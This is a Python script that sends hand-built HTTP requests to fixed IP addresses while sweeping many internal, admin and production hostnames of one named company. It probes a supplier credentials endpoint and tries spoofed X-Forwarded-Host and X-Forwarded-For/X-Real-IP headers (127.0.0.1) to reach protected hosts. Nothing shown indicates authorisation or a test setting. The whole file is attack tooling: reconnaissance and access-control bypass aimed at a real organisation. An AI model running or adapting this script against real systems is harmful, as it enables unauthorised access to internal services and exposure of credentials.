import socket, time

def raw(ip, port, payload, timeout=7, cap=8000):
    t0 = time.time()
    try:
        s = socket.create_connection((ip, port), 5)
        s.settimeout(timeout)
        s.sendall(payload)
        d = b''
        while len(d) < cap:
            try:
                c = s.recv(4096)
            except socket.timeout:
                break
            if not c:
                break
            d += c
        s.close()
        h, _, b = d.partition(b'\r\n\r\n')
        ls = h.split(b'\r\n')
        st = ls[0].decode('latin1', 'replace') if ls else ''
        hd = {}
        for l in ls[1:25]:
            ll = l.decode('latin1', 'replace')
            if ':' in ll:
                k, v = ll.split(':', 1)
                hd[k.strip().lower()] = v.strip()
        return st, hd, b, round(time.time() - t0, 1)
    except Exception as e:
        return 'ERR ' + repr(e)[:60], {}, b'', round(time.time() - t0, 1)

def geth(ip, host, path='/', extra='', ver='HTTP/1.1'):
    if ver == 'HTTP/1.0':
        return ('GET %s HTTP/1.0\r\n%sConnection: close\r\n\r\n' % (path, ('Host: %s\r\n' % host if host else '') + extra)).encode()
    return ('GET %s HTTP/1.1\r\nHost: %s\r\nUser-Agent: Mozilla/5.0\r\nAccept: */*\r\n%sConnection: close\r\n\r\n' % (path, host, extra)).encode()

def sig(r):
    st, hd, b, t = r
    return '%s|srv=%s|xsq=%s|len=%d|B=%r' % (st[:22], (hd.get('server') or '')[:12], (hd.get('x-squid-error') or '')[:20], len(b), b[:30])

V3 = 'Accept: application/vnd.rewardgateway+json; version=3.0\r\n'

CORE = ['api.rewardgateway.net', 'admin-api.rewardgateway.net', 'internal.rewardgateway.net',
        'retailmeta.rewardgateway.net', 'api-gateway.production.aws.rewardgateway.net',
        'inbound.production.aws.rewardgateway.net', 'api-gateway.testing.aws.rewardgateway.net',
        'admin-api.internal.rewardgateway.net', 'retailmeta.internal.rewardgateway.net',
        'api.internal.rewardgateway.net', 'internal-api.rewardgateway.net',
        'admin.rewardgateway.net', 'admin.internal.rewardgateway.net',
        'admin-api.rewardgateway.com', 'retailmeta.rewardgateway.com', 'internal.rewardgateway.com',
        'api.rewardgateway.com', 'www.rewardgateway.com', 'manage.rewardgateway.com',
        'app.rewardgateway.com', 'api.production.aws.rewardgateway.net',
        'admin-api.production.aws.rewardgateway.net', 'retailmeta.production.aws.rewardgateway.net',
        'internal.production.aws.rewardgateway.net', 'admin-api.aws.rewardgateway.net',
        'retailmeta.aws.rewardgateway.net', 'internal.aws.rewardgateway.net',
        'api.aws.rewardgateway.net', 'rewardgateway.net', 'rewardgateway.com',
        'localhost', '127.0.0.1', '3.33.252.102', 'api.rewardgateway.net:80',
        'api.rewardgateway.net:443', 'admin-api.rewardgateway.net:80',
        'foo.internal.rewardgateway.net', 'gateway.internal.rewardgateway.net',
        'rgcore.internal.rewardgateway.net', 'admin-api.rgcore.internal.rewardgateway.net']

def sweep(ip, hosts, path='/', extra=''):
    gr = {}
    for h in hosts:
        r = raw(ip, 80, geth(ip, h, path, extra))
        gr.setdefault(sig(r), []).append(h)
    for k, v in gr.items():
        print('GRP(%d) %s << %s' % (len(v), k, ','.join(v)[:170]), flush=True)

print('== A baseline full error body', flush=True)
r = raw('3.33.252.102', 80, geth('3.33.252.102', 'api.rewardgateway.net', '/'))
print(sig(r)[:160])
print('BODY', repr(r[2][60:430]), flush=True)

print('== B host sweep 3.33.252.102:80 / %d hosts ==' % len(CORE), flush=True)
sweep('3.33.252.102', CORE)

print('== C path sweep host=api.rewardgateway.net ==', flush=True)
for p in ['/healthz', '/v3/retailmeta/suppliers', '/v3/retailmeta/suppliers/1/credentials', '/v3/schemes', '/.well-known']:
    r = raw('3.33.252.102', 80, geth('3.33.252.102', 'api.rewardgateway.net', p, V3))
    print('P', p, sig(r)[:114], flush=True)

print('== D other 3 GA IPs core hosts (grouped per IP) ==', flush=True)
SUB = ['api.rewardgateway.net', 'admin-api.rewardgateway.net', 'internal.rewardgateway.net',
       'retailmeta.rewardgateway.net', 'api.testing.aws.rewardgateway.net',
       'inbound.production.aws.rewardgateway.net']
for ip in ['15.197.228.68', '52.223.15.82', '3.33.145.221']:
    print('--IP', ip)
    sweep(ip, SUB)

print('== E header/version variants (dst 3.33.252.102) ==', flush=True)
VARS = [('http10_nohost', geth('3.33.252.102', None, '/', '', 'HTTP/1.0')),
        ('http11_nohost', b'GET / HTTP/1.1\r\nUser-Agent: Mozilla/5.0\r\nConnection: close\r\n\r\n'),
        ('xhf_admin', geth('3.33.252.102', 'api.rewardgateway.net', '/', 'X-Forwarded-Host: admin-api.rewardgateway.net\r\nX-Forwarded-For: 127.0.0.1\r\nX-Real-IP: 127.0.0.1\r\n')),
        ('options', b'OPTIONS / HTTP/1.1\r\nHost: api.rewardgateway.net\r\nConnection: close\r\n\r\n')]
for n, pl in VARS:
    r = raw('3.33.252.102', 80, pl)
    print('E', n, sig(r)[:114], flush=True)
print('END', flush=True)
